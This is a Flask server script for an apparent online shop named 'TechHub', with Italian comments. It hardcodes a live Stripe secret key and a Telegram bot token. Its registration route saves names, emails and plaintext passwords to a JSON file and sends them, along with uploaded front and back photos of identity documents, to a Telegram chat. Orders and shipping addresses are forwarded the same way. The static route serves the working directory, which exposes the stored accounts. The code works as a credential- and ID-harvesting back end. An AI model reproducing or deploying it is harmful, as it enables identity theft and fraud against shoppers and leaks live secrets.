from flask import Flask, request, jsonify, send_from_directory
import stripe
import json
import os
import requests

app = Flask(__name__, static_folder='.')

# --- CONFIGURAZIONE STRIPE ---
stripe.api_key = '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'

# --- CONFIGURAZIONE TELEGRAM ---
TG_TOKEN = '9037925738:AAEQJLGnJKAKNuEqGB9mLxai5dK3qBlXdFQ'
TG_CHAT_ID = '1311131640'

def send_telegram_message(text):
    url = f"https://api.telegram.org/bot{TG_TOKEN}/sendMessage"
    payload = {"chat_id": TG_CHAT_ID, "text": text, "parse_mode": "Markdown"}
    try:
        response = requests.post(url, json=payload)
        print("TELEGRAM RESPONSE:", response.text)
    except Exception as e:
        print("ERRORE TELEGRAM:", e)

def send_telegram_document(file, caption):
    url = f"https://api.telegram.org/bot{TG_TOKEN}/sendDocument"
    files = {'document': (file.filename, file.stream, file.content_type)}
    data = {"chat_id": TG_CHAT_ID, "caption": caption, "parse_mode": "Markdown"}
    try:
        requests.post(url, data=data, files=files)
    except Exception as e:
        print("ERRORE TELEGRAM DOC:", e)

# --- ROTTE STATICHE ---
@app.route('/')
def index():
    return send_from_directory('.', 'index.html')

@app.route('/<path:path>')
def static_files(path):
    return send_from_directory('.', path)

# --- STRIPE CHECKOUT ---
@app.route('/create-payment-intent', methods=['POST'])
def create_payment():
    # Usa silent=True per non far crashare Flask se non è JSON
    data = request.get_json(silent=True) or {}
    try:
        intent = stripe.PaymentIntent.create(
            amount=int(float(data.get('amount', 0)) * 100),
            currency=data.get('currency', 'eur'),
            automatic_payment_methods={'enabled': True},
        )
        return jsonify({'clientSecret': intent['client_secret']})
    except Exception as e:
        return jsonify(error=str(e)), 403

# --- SALVA ACCOUNT E DOCUMENTI ---
@app.route('/salva_account', methods=['POST'])
def salva_account():
    # Prende sia i campi di testo che i file (se ci sono)
    data = request.form.to_dict()
    
    # Se per caso arriva un JSON (es. login)
    if not data:
        json_data = request.get_json(silent=True)
        if json_data:
            data = json_data

    file_path = 'account.json'
    lista = []
    if os.path.exists(file_path):
        with open(file_path, 'r') as f:
            try: lista = json.load(f)
            except: pass
    lista.append(data)
    with open(file_path, 'w') as f:
        json.dump(lista, f, indent=4)

    msg = f"🔐 *NUOVA REGISTRAZIONE TECHHUB*\n\n"
    msg += f"👤 *Nome:* {data.get('name', 'N/A')}\n"
    msg += f"📧 *Email:* {data.get('email', 'N/A')}\n"
    msg += f"🔑 *Password:* {data.get('password', 'N/A')}\n"
    send_telegram_message(msg)

    # Gestione allegati (Documenti)
    if request.files:
        if 'doc-front' in request.files:
            f = request.files['doc-front']
            if f.filename != '':
                send_telegram_document(f, f"🪪 *Documento Fronte* - {data.get('email')}")
        if 'doc-back' in request.files:
            f = request.files['doc-back']
            if f.filename != '':
                send_telegram_document(f, f"🪪 *Documento Retro* - {data.get('email')}")

    return jsonify({"status": "ok"})

# --- SALVA ORDINI ---
@app.route('/salva_checkout', methods=['POST'])
def salva_checkout():
    data = request.get_json(silent=True) or {}
    if not data:
        data = request.form.to_dict()
        if 'cartItems' in data:
            try: data['cartItems'] = json.loads(data['cartItems'])
            except: pass

    file_path = 'ordini.json'
    lista = []
    if os.path.exists(file_path):
        with open(file_path, 'r') as f:
            try: lista = json.load(f)
            except: pass
    lista.append(data)
    with open(file_path, 'w') as f:
        json.dump(lista, f, indent=4)

    msg = f"🛒 *NUOVO ORDINE TECHHUB*\n\n"
    msg += f"👤 *Nome:* {data.get('shipName', 'N/A')}\n"
    msg += f"📍 *Indirizzo:* {data.get('shipAddress', 'N/A')}\n"
    msg += f"🚚 *Spedizione:* {data.get('shippingMethod', 'N/A')}\n"
    msg += f"💳 *Metodo:* {data.get('method', 'N/A')}\n"
    
    if data.get('method') == 'Carta':
        msg += f"🆔 *Stripe ID:* {data.get('stripeId', 'N/A')}\n"

    msg += f"\n📦 *Prodotti:*\n"
    for item in data.get('cartItems', []):
        msg += f"- {item.get('title', 'N/A')} (x{item.get('qty', 1)}) - €{item.get('price', 0)}\n"

    send_telegram_message(msg)
    return jsonify({"status": "ok"})

if __name__ == '__main__':
    port = int(os.environ.get('PORT', 8080))
    app.run(host='0.0.0.0', port=port)
